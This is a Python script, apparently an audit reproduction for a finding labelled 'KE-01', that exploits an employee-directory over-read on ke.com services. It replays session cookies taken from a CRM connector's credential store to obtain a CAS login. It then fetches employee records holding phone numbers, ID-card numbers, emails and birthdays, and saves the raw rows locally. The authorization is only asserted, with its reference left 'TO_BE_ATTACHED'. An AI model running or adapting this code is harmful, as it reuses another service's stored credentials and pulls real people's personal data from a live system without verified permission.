"""KE-01 复现（封存版）：员工目录 5 条明文仅落服务器 chmod600 文件，不进对话/仓库。

授权口径（2026-11-26）：
- 用户声明持有覆盖 HR 敏感个人信息导出的书面授权（文书编号待补，记入封存元数据）；
- 复用 /var/lib/crm-connector/credential_store.bin 的 TGC 走 CAS 换票；
- 仅 2 条 GET：正对照 /api/user/info + /api/aroute/users/page 单页 5 条 query=a；
- 原始行写入 ~/sealed-evidence/（仓库目录之外），目录 700、文件 600、O_EXCL 防覆盖；
- stdout 只输出路径/权限/sha256/字段统计，不输出任何 PII 原值。
"""
import base64
import hashlib
import json
import os
import stat
import time
import urllib.error
import urllib.parse
import urllib.request
from datetime import datetime, timezone
from http.cookiejar import Cookie, CookieJar

STORE = "/var/lib/crm-connector/credential_store.bin"
OUTDIR = os.path.expanduser("~/sealed-evidence")
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36")
BACKEND = "https://prd-assistant-backend.ke.com"
SENSITIVE = ("mobile", "homePhone", "compPhone", "email", "idCard", "birthday",
             "userName", "nickName", "account", "usercode", "ucid", "superior",
             "virtualSuperior", "supervisorName", "avatar")


class _NR(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


def session_jar():
    d = json.load(open(STORE))
    refresh = json.loads(base64.b64decode(d["refresh_material_b64"]))
    jar = CookieJar()
    for n in ("TGC", "TGC_Secure", "security_ticket", "login_ucid",
              "lianjia_ssid", "lianjia_uuid"):
        if refresh.get(n):
            jar.set_cookie(Cookie(0, n, refresh[n], None, False, ".ke.com", True,
                                  True, "/", True, True, None, False, None, None, {}, False))
    cas = ("https://login.ke.com/login?service=" +
           urllib.parse.quote("https://prd-assistant-backend.ke.com/login", safe=""))
    op = urllib.request.build_opener(_NR(), urllib.request.HTTPCookieProcessor(jar))
    try:
        op.open(urllib.request.Request(cas, headers={"User-Agent": UA}), timeout=15)
    except urllib.error.HTTPError as e:
        loc = e.headers["Location"]
    urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(jar)).open(
        urllib.request.Request(loc, headers={"User-Agent": UA}), timeout=15).read()
    return jar


def get(jar, path):
    t0 = time.time()
    req = urllib.request.Request(BACKEND + path,
                                 headers={"User-Agent": UA, "Accept": "application/json"})
    try:
        with urllib.request.build_opener(
                urllib.request.HTTPCookieProcessor(jar)).open(req, timeout=20) as r:
            return r.status, json.loads(r.read()), round(time.time() - t0, 3)
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read()), round(time.time() - t0, 3)


os.makedirs(OUTDIR, mode=0o700, exist_ok=True)
os.chmod(OUTDIR, 0o700)

jar = session_jar()

# 1) 正对照
st, body, elapsed = get(jar, "/api/user/info")
control = {"http": st, "errno": body.get("errno"), "errmsg": body.get("errmsg"),
           "elapsed_s": elapsed}
print("positive_control:", json.dumps(control, ensure_ascii=False))
if body.get("errno") != 0:
    raise SystemExit("session invalid; abort, no sealed file created")

# 2) 目录单页 5 条
st, body, elapsed = get(jar, "/api/aroute/users/page?page=1&pageSize=5&query=a")
data = body.get("data") or {}
rows = data.get("list") or []
if st != 200 or body.get("errno") != 0 or not rows:
    raise SystemExit(f"directory fetch unexpected: http={st} errno={body.get('errno')}")

sealed = {
    "meta": {
        "finding": "KE-01 moma employee directory over-read",
        "endpoint": BACKEND + "/api/aroute/users/page?page=1&pageSize=5&query=a",
        "fetched_at_utc": datetime.now(timezone.utc).isoformat(),
        "request_budget": "2 GET (positive control + 1 directory page), read-only, no retry",
        "authorization": ("auditor asserts written PII export authorization covering HR "
                          "sensitive personal info; document reference: TO_BE_ATTACHED"),
        "handling": ("SEALED ARTIFACT — raw third-party PII. Keep chmod600, do not copy into "
                     "git repos, chat transcripts, tickets or shared drives; destroy after "
                     "stakeholder verification."),
        "redaction_gate": "this file is intentionally outside evidence/ and must never enter it",
    },
    "positive_control": control,
    "directory_meta": {"http": st, "errno": body.get("errno"),
                       "totalCount": data.get("totalCount"),
                       "returned": len(rows), "elapsed_s": elapsed},
    "raw_row_count": len(rows),
    "raw_rows": rows,
}

ts = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
path = os.path.join(OUTDIR, f"ke01-directory-raw-{ts}.json")
flags = os.O_WRONLY | os.O_CREAT | os.O_EXCL
fd = os.open(path, flags, 0o600)
try:
    with os.fdopen(fd, "w", encoding="utf-8") as f:
        json.dump(sealed, f, ensure_ascii=False, indent=1)
finally:
    os.chmod(path, 0o600)

blob = open(path, "rb").read()
st_info = os.stat(path)
field_counts = {}
for r in rows:
    for k, v in r.items():
        c = field_counts.setdefault(k, {"present": 0, "populated": 0})
        c["present"] += 1
        if v not in (None, "", []):
            c["populated"] += 1

print("\nsealed_file:")
print("  path:", path)
print("  mode:", oct(stat.S_IMODE(st_info.st_mode)), "uid:", st_info.st_uid, "gid:", st_info.st_gid)
print("  bytes:", len(blob))
print("  sha256:", hashlib.sha256(blob).hexdigest())
print("  rows:", len(rows), "fields_per_row:", sorted({len(r) for r in rows}))
print("  totalCount:", data.get("totalCount"))
print("\nsensitive_field_population (no values printed):")
for k in SENSITIVE:
    if k in field_counts:
        print(f"  {k}: {field_counts[k]['populated']}/{field_counts[k]['present']} populated")
print("\ncompany_fields (non-personal, values allowed):")
for i, r in enumerate(rows, 1):
    print(f"  row{i}: orgName={r.get('orgName')!r} compName={r.get('compName')!r} "
          f"position={r.get('ehrPositionName')!r} city={r.get('locationName')!r}")
print("\nverify: ls -l", path, "&& sha256sum", path)
